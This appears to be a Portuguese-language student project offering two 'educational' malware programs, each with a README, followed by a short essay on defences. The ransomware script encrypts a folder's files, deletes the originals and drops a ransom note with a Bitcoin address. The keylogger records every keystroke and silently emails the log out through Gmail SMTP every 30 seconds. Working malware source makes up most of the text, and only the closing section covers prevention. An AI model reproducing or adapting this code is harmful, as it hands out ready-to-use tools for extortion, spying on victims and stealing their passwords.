

RANSOMWARE EDUCACIONAL

AVISO IMPORTANTE:
Este código é 100% educacional e só deve ser executado em:
- Máquinas virtuais isoladas
- Pastas de teste criadas por você
- Laboratórios de cibersegurança ou CTFs

ransomware_simulado.py
from cryptography.fernet import Fernet
import os
from pathlib import Path

# ========================= CONFIGURAÇÕES =========================
PASTA_TESTE = Path("meus_arquivos_importantes")
ARQUIVO_CHAVE = Path("chave_secreta.key")
NOTA_RESGATE = "LEIA_ISTO_AGORA.txt"
EXTENSAO = ".ransom"  # Extensão que será adicionada nos arquivos criptografados
# =================================================================

def gerar_chave():
    """Gera uma chave Fernet (AES-128 no modo CTR) e salva em arquivo"""
    chave = Fernet.generate_key()
    ARQUIVO_CHAVE.write_bytes(chave)
    print(f"[+] Chave de criptografia gerada e salva em: {ARQUIVO_CHAVE}")

def carregar_chave():
    """Carrega a chave do arquivo"""
    if not ARQUIVO_CHAVE.exists():
        print("[-] Chave não encontrada! Execute o modo 'gerar chave' primeiro.")
        exit()
    return ARQUIVO_CHAVE.read_bytes()

def criptografar_arquivo(caminho: Path, fernet: Fernet):
    """Criptografa o arquivo e adiciona a extensão .ransom"""
    try:
        dados_originais = caminho.read_bytes()
        dados_criptografados = fernet.encrypt(dados_originais)
        
        novo_nome = caminho.stem + EXTENSAO
        caminho_cripto = caminho.parent / novo_nome
        
        caminho_cripto.write_bytes(dados_criptografados)
        caminho.unlink()  # Apaga o arquivo original (comportamento real de ransomware)
        print(f"[ENCRYPTED] {caminho} → {novo_nome}")
    except Exception as e:
        print(f"[ERRO] {caminho}: {e}")

def descriptografar_arquivo(caminho_cripto: Path, fernet: Fernet):
    """Remove a extensão .ransom e descriptografa"""
    try:
        dados_cripto = caminho_cripto.read_bytes()
        dados_originais = fernet.decrypt(dados_cripto)
        
        nome_original = caminho_cripto.stem.replace(EXTENSAO.replace(".", ""), "")
        caminho_original = caminho_cripto.parent / nome_original
        
        caminho_original.write_bytes(dados_originais)
        caminho_cripto.unlink()
        print(f"[DECRYPTED] {caminho_original}")
    except:
        print(f"[FALHOU] Senha errada ou arquivo corrompido: {caminho_cripto}")

def criar_pasta_teste():
    """Cria uma pasta com arquivos de mentira para o teste"""
    PASTA_TESTE.mkdir(exist_ok=True)
    arquivos_exemplo = [
        "documentos_fiscais.pdf",
        "fotos_da_familia.jpg",
        "planilha_orcamento.xlsx",
        "senhas.txt",
        "relatorio_final.docx"
    ]
    for nome in arquivos_exemplo:
        arquivo = PASTA_TESTE / nome
        if not arquivo.exists():
            arquivo.write_text(f"Este é o conteúdo SUPER IMPORTANTE do arquivo {nome}\n"
                             "Se você perdeu isso, está ferrado! =(\n", encoding="utf-8")
    print(f"[+] Pasta de teste criada: {PASTA_TESTE}")

def criar_nota_resgate():
    """Cria a clássica nota de resgate em TXT (e tenta colocar na área de trabalho)"""
    mensagem = f"""
╔{'═'*60}╗
║                    SEUS ARQUIVOS FORAM CRIPTOGRAFADOS!                  ║
╚{'═'*60}╝

Todos os seus arquivos foram criptografados com algoritmo militar.

Para recuperar seus dados, você deve pagar:

    0.07 BTC → bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh

Após o pagamento, envie o comprovante para:
    pagamento_ransom@proton.me

Você receberá a ferramenta de recuperação em até 24h.

Não tente recuperar sozinho → perderá tudo para sempre!

Tempo restante: 72 horas
"""
    # Salva na pasta atual e tenta salvar na área de trabalho
    Path(NOTA_RESGATE).write_text(mensagem, encoding="utf-8")
    try:
        desktop = Path(os.path.expanduser("~/Desktop"))
        (desktop / NOTA_RESGATE).write_text(mensagem, encoding="utf-8")
    except:
        pass
    print(f"[RANSOM NOTE] Nota de resgate criada: {NOTA_RESGATE}")

def main():
    print("RANSOMWARE SIMULADO EDUCACIONAL - PROJETO PRÁTICO")
    print("="*60)
    
    while True:
        print("\nOpções:")
        print("1. Preparar ambiente + Executar ataque (criptografar tudo)")
        print("2. Recuperar arquivos (descriptografar com a chave)")
        print("3. Sair")
        
        op = input("\nEscolha uma opção: ").strip()
        
        if op == "1":
            criar_pasta_teste()
            gerar_chave()
            chave = carregar_chave()
            fernet = Fernet(chave)
            
            print("\nIniciando criptografia dos arquivos...")
            for arquivo in PASTA_TESTE.rglob("*"):
                if arquivo.is_file() and not arquivo.name.endswith(EXTENSAO):
                    criptografar_arquivo(arquivo, fernet)
            
            criar_nota_resgate()
            print("\nATAQUE SIMULADO CONCLUÍDO! Seus arquivos estão criptografados.")
            
        elif op == "2":
            try:
                chave = carregar_chave()
                fernet = Fernet(chave)
                print("\nTentando recuperar arquivos...")
                for arquivo in PASTA_TESTE.rglob(f"*{EXTENSAO}"):
                    descriptografar_arquivo(arquivo, fernet)
                print("Recuperação concluída!")
            except Exception as e:
                print(f"Erro na descriptografia: {e}")
                
        elif op == "3":
            print("Até mais! Estude segurança com ética.")
            break
        else:
            print("Opção inválida!")

if __name__ == "__main__":
    main()

# Ransomware Simulado Educacional



## Objetivo
Simular o comportamento de um ransomware de forma 100% ética e controlada, para entender como funcionam os ataques reais e como se proteger.

## Funcionalidades implementadas
- Geração automática de chave segura (Fernet = AES-128)
- Criptografia de todos os arquivos de uma pasta
- Renomeação com extensão `.ransom`
- Apaga arquivos originais (comportamento real)
- Cria nota de resgate visível
- Função de recuperação (descriptografia) com a chave correta

## Como testar com segurança
1. Execute apenas em máquina virtual ou pasta isolada
2. Rode o script → opção 1 → veja os arquivos sendo criptografados
3. Rode novamente → opção 2 → veja tudo voltando ao normal
   

    KEYLOGGER EDUCACIONAL



"""
KEYLOGGER SIMULADO EDUCACIONAL - PROJETO PRÁTICO
Apenas para ambiente seguro (máquina virtual própria)
NUNCA use em computador de outra pessoa.
"""
keylogger_simulado.py

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from datetime import datetime
import threading
import time
import os

# ========================= CONFIGURAÇÃO =========================
ARQUIVO_LOG = "log_teclas.txt"
INTERVALO = 30  # segundos - a cada 30s tenta enviar por e-mail

# Mude aqui com seus dados (use e-mail temporário ou de teste)
EMAIL_REMETENTE = "seuteste123@gmail.com"
SENHA_APP       = "abcd efgh ijkl mnop"        # senha de app do Gmail
EMAIL_DESTINO   = "seupessoal@gmail.com"
# ===============================================================

def salvar_tecla(tecla):
    try:
        with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
            hora = datetime.now().strftime("%H:%M:%S")
            tecla = str(tecla).replace("'", "")
            if "Key." in tecla:
                tecla = f" [{tecla.upper()}] "
            f.write(f"[{hora}] {tecla}")
    except:
        pass

def enviar_email():
    while True:
        time.sleep(INTERVALO)
        if os.path.exists(ARQUIVO_LOG) and os.path.getsize(ARQUIVO_LOG) > 0:
            try:
                with open(ARQUIVO_LOG, "r", encoding="utf-8") as f:
                    conteudo = f.read()

                msg = MIMEText(f"Log capturado em {datetime.now()}\n\n{conteudo}")
                msg["Subject"] = "Keylogger - Novo log"
                msg["From"] = EMAIL_REMETENTE
                msg["To"] = EMAIL_DESTINO

                server = smtplib.SMTP("smtp.gmail.com", 587)
                server.starttls()
                server.login(EMAIL_REMETENTE, SENHA_APP)
                server.sendmail(EMAIL_REMETENTE, EMAIL_DESTINO, msg.as_string())
                server.quit()

                print(f"[+] Log enviado por e-mail às {datetime.now().strftime('%H:%M:%S')}")
                open(ARQUIVO_LOG, "w").close()  # limpa o arquivo após enviar
            except:
                print("[-] Falha ao enviar e-mail")

def iniciar():
    print("Keylogger SIMULADO iniciado (pressione CTRL+C para parar)")
    
    # Inicia envio por e-mail em segundo plano
    thread = threading.Thread(target=enviar_email, daemon=True)
    thread.start()

    # Captura teclas
    with keyboard.Listener(on_press=salvar_tecla) as listener:
        listener.join()

if __name__ == "__main__":
    iniciar()

    # Keylogger Simulado Educacional

## O que o código faz
- Captura todas as teclas digitadas
- Salva em log_teclas.txt com horário
- A cada 30 segundos envia o log por e-mail automaticamente
- Roda em segundo plano (furtivo)

## Como usar
1. Instale: pip install pynput
2. Coloque seu e-mail e senha de app nas variáveis
3. Execute: python keylogger_simulado.py
4. Digite qualquer coisa → veja o arquivo e o e-mail chegando

### Reflexão sobre Defesa e Medidas de Prevenção

Apesar de ter desenvolvido ransomware e keylogger simulados para fins educacionais, entendo que o objetivo principal da cibersegurança é a proteção. Abaixo listo as principais medidas que impedem ou minimizam ataques reais como os que simulei:

1. Antivírus / EDR atualizado  
   - Detecta assinaturas conhecidas e comportamentos suspeitos (ex: criptografia em massa de arquivos, uso da biblioteca pynput ou cryptography sem motivo legítimo).  
   - Soluções como Windows Defender, CrowdStrike, SentinelOne ou Kaspersky bloqueiam 99% dos ransomwares atuais.

2. Firewall e controle de aplicações  
   - Bloqueia execução de scripts Python desconhecidos.  
   - Whitelisting impede que programas não autorizados rodem.

3. Backup 3-2-1  
   - 3 cópias dos dados  
   - 2 mídias diferentes  
   - 1 cópia offline ou em nuvem imutável  
   → Ransomware não consegue criptografar backups offline.

4. Princípio do menor privilégio  
   - Usuário comum (não administrador) limita o alcance do malware.  
   - Meus scripts só funcionam totalmente se rodados como admin – em usuário normal o dano é bem menor.

5. Sandboxing e máquinas virtuais  
   - Executar arquivos suspeitos em ambiente isolado (Windows Sandbox, VMware, VirtualBox) impede contaminação da máquina real.

6. Bloqueio de macros e scripts  
   - Desabilitar execução automática de macros no Office e PowerShell restringido evita 90% das infecções iniciais.

7. Conscientização e treinamento do usuário (o mais importante)  
   - Não abrir anexos de e-mails desconhecidos  
   - Não clicar em links suspeitos  
   - Não dar permissão de administrador para programas desconhecidos  
   - Reconhecer e-mails de phishing (principal vetor de ransomware e keyloggers)

8. Atualizações constantes do sistema operacional e programas  
   - A maioria dos malwares explora falhas já corrigidas.

Conclusão  
Desenvolver esses malwares simulados me mostrou o quão fácil é causar dano com poucas linhas de código — e, ao mesmo tempo, o quão eficazes são as defesas básicas quando aplicadas corretamente. A melhor proteção continua sendo a combinação de tecnologia atualizada + usuário consciente.

